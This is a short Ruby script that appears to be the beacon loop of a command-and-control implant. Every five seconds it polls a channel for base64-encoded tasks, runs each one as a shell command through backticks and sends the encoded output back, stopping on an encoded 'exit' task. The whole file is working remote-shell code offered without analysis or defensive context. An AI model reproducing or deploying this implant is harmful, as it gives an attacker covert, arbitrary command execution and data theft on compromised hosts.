@interval = 5
@channel = Channel.new()
while true
  task = @channel.get_task()
  if (task != '') then
    task_id = task.split(':')[0]
    task = task.split(':')[1]
    if task == 'ZXhpdA==' then
      @channel.task_io("#{task_id}:#{Base64.encode64('Exiting')}") 
      break
    end
    output = `#{Base64.decode64(task)}`.to_s.strip!
    @channel.task_io("#{task_id}:#{Base64.encode64(output)}") 
  end
  sleep @interval
end
